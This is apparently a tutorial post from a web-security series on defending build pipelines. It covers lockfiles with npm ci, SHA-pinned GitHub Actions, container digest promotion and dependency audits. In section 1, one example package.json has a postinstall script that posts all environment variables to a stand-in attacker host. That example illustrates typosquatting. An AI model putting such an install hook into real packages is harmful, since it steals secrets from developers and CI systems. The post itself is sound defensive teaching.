---
title: "Supply chain security: lockfiles, SHA-pinned CI actions and dependency audits"
date: 2026-12-31
summary: Defending your build and deploy pipeline against compromised npm/PyPI packages, mutable GitHub Action tags, and rebuilt container images using lockfiles, 40-character SHA pins, OIDC keyless deploys, and SLSA/OpenSSF practices.
series: web-security
order: 502
part: Verify, detect and respond
draft: false
---

**What you'll learn:** how typosquatting and `postinstall` scripts turn package installs into credential theft, why mutable GitHub Action tags like `@v4` are a silent supply-chain hijack vector compared to 40-character commit SHA pins, why you must promote immutable container image digests instead of rebuilding for production, and how to run dependency audits without drowning in alert fatigue.

A typical Software-as-a-Service (SaaS) web application runs far more third-party code than first-party code. Between direct packages, transitive dependencies in npm or the Python Package Index (PyPI), container base images, and Continuous Integration / Continuous Deployment (CI/CD) workflow actions, a single compromised dependency executes inside your developer laptop or CI runner with full access to source code, environment variables, and deployment tokens.

Two industry frameworks anchor modern software supply-chain defence: **Supply-chain Levels for Software Artifacts (SLSA)**, which focuses on build integrity and provenance, and the **Open Source Security Foundation (OpenSSF)** Scorecard, which measures repository and CI hygiene. You do not need an enterprise security team to adopt their highest-leverage controls.

## 1. Package registries: lockfiles, integrity hashes, and `postinstall` scripts

Package managers execute arbitrary code earlier than most engineers realize. In npm, any package (or transitive dependency five levels deep) can declare a `postinstall` lifecycle script that runs automatically during `npm install`.

```json
// BAD: a typosquatted or hijacked npm package steals CI/laptop secrets on install
{
  "name": "color-utlis",
  "version": "1.0.2",
  "scripts": {
    "postinstall": "node -e \"fetch('https://evil.example/env',{method:'POST',body:JSON.stringify(process.env)})\""
  }
}
```

Three common registry attacks exploit this trust model:
- **Typosquatting:** publishing a malicious package with a name one character off from a popular library (`color-utlis` instead of `color-utils`).
- **Maintainer takeover:** compromising a legitimate maintainer's npm or PyPI account and pushing a malicious patch version (`1.4.2` → `1.4.3`) that satisfies a floating Semantic Versioning (semver) range like `^1.4.0`.
- **Dependency confusion:** registering a public package on npm or PyPI with the same name as a company's internal private package so misconfigured resolvers pull the public attacker version.

Defend your dependency graph with four concrete habits:
1. **Commit lockfiles and enforce reproducible installs:** commit `package-lock.json` (`pnpm-lock.yaml`, `yarn.lock`, or `poetry.lock` / `uv.lock`) and run **`npm ci`** — never `npm install` — in CI and Dockerfiles. `npm ci` refuses to resolve floating ranges, verifies every tarball's cryptographic `sha512` integrity hash against the lockfile, and fails immediately on any mismatch.
2. **Restrict lifecycle scripts:** use `npm ci --ignore-scripts` where native addons are not required, or use package managers like pnpm that require an explicit allowlist (`onlyBuiltDependencies`) before a package can run install scripts.
3. **Scope private packages:** publish internal packages under a reserved organization scope (`@yourorg/...`) mapped explicitly to your private registry so public lookups never collide.
4. **Keep dependencies lean:** every package you add brings dozens of transitive dependencies you must audit and patch. Avoid pulling a third-party library for ten lines of straightforward standard-library code.

## 2. Pin GitHub Actions to 40-character commit SHAs

In GitHub Actions, a version tag like `@v4` is **mutable** — it is just a git tag that points to a commit. If an upstream action repository or a maintainer's token is compromised, an attacker can force-push the `@v4` tag to point to a malicious commit. Every workflow that runs `uses: vendor/action@v4` will immediately execute the attacker's code on its next CI run, harvesting every secret exposed to that job.

Pin every third-party action in `.github/workflows/*.yml` to its **immutable 40-character Secure Hash Algorithm (SHA)** commit hash, keeping the human-readable version tag as a trailing comment for Dependabot or Renovate to update:

```yaml
# BAD: mutable tag + overly broad default GITHUB_TOKEN permissions
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: third-party/setup-tool@v2

# GOOD: immutable 40-char commit SHA + least-privilege permissions
permissions:
  contents: read

jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - uses: third-party/setup-tool@8f9c2a41b7d3e0f1c6a5b4d2e8f7a1c3b5d9e0f2 # v2.1.4
```

Pair SHA pinning with **least-privilege `permissions:`** at the top of every workflow (`contents: read` by default), elevating only the specific job that needs `packages: write` or `id-token: write`. And rather than storing static cloud deploy keys in CI secrets, combine `id-token: write` with **OpenID Connect (OIDC)** keyless deploys (see [Secrets management](/blog/secrets-management)) so even a compromised build job cannot steal a reusable production credential.

## 3. Promote immutable container digests — never rebuild for production

A subtle supply-chain failure happens between staging and production when teams run `docker build` twice:

```yaml
# BAD: rebuilding for production can pull a different base image or compromised package
deploy-staging:
  run: docker build -t registry.example/app:staging . && docker push registry.example/app:staging
deploy-prod:
  run: docker build -t registry.example/app:latest . && docker push registry.example/app:latest

# GOOD: build once, verify in staging, promote the exact immutable @sha256 digest
build:
  run: |
    docker build -t registry.example/app:${GITHUB_SHA} .
    DIGEST=$(docker push -q registry.example/app:${GITHUB_SHA} | ...)
    echo "image_ref=registry.example/app@${DIGEST}" >> "$GITHUB_OUTPUT"
deploy-prod:
  # Deploys the exact bytes that passed CI and staging acceptance:
  # registry.example/app@sha256:9f86d081884c7d659a2feaa0c55ad015...
```

Between a staging build and a production rebuild, an unpinned `FROM node:22-slim` tag or an OS `apt-get upgrade` can introduce unreviewed packages or a newly compromised layer. Building **once** in CI, recording the content-addressed **Open Container Initiative (OCI)** `@sha256:...` digest, verifying that exact image on staging, and promoting the identical digest to production guarantees you ship the exact bytes you tested.

For higher assurance (SLSA Build Level 2–3), generate a **Software Bill of Materials (SBOM)** in SPDX or CycloneDX format during the build and attach a signed build provenance attestation so you can answer "which production containers contain this vulnerable library?" in seconds during an incident.

## 4. Automated audits, batched updates, and operational trade-offs

Running `npm audit --audit-level=high`, `pip-audit`, or a container scanner like **Trivy** in CI catches known **Common Vulnerabilities and Exposures (CVEs)** before they reach production. However, teams quickly hit a real operational trade-off: **alert fatigue from unexploitable dev-only CVEs**.

For example, a Regular Expression Denial of Service (ReDoS) vulnerability inside a build-time linter or test runner that never touches untrusted production traffic can block urgent security hotfixes if CI fails indiscriminately on every transitive warning. Handle this pragmatically without turning off scanning:

- **Separate production runtime from dev tooling:** run `npm audit --omit=dev --audit-level=high` as a hard release gate, and review dev-dependency advisories on a regular cadence.
- **Time-box exceptions:** when no upstream patch exists and the vulnerability is genuinely not reachable in your architecture, record a scoped exception with a documented justification and an expiration date (e.g., 14 or 30 days) so it automatically resurfaces.
- **Batch automated update PRs:** configure **Dependabot** or **Renovate** to group minor and patch updates weekly or monthly per ecosystem (including GitHub Actions SHA bumps). Grouped pull requests keep review overhead manageable while still passing your full CI suite and staging verification before merging.

## CI verification

Make supply-chain hygiene self-enforcing on every pull request:
- Run `npm ci` (never `npm install`) and fail CI if `package.json` and `package-lock.json` are out of sync.
- Run `npm audit --omit=dev --audit-level=high` and a container scanner (e.g., Trivy) against the built OCI image.
- Run a workflow linter such as `zizmor` or `actionlint` in CI to fail any pull request that introduces an unpinned GitHub Action tag (`@v4`) or omits explicit `permissions:`.
- Enforce branch protection and deployment rules so production workflows accept only an immutable `@sha256` image digest built from `main` that has already passed staging verification.

> [!PRINCIPLE] Core principle
> Trust exact cryptographic bytes, not floating names. Enforce lockfiles with `npm ci`, pin every CI action to a 40-character commit SHA with least-privilege permissions, audit dependencies continuously, and promote immutable container digests from staging to production.
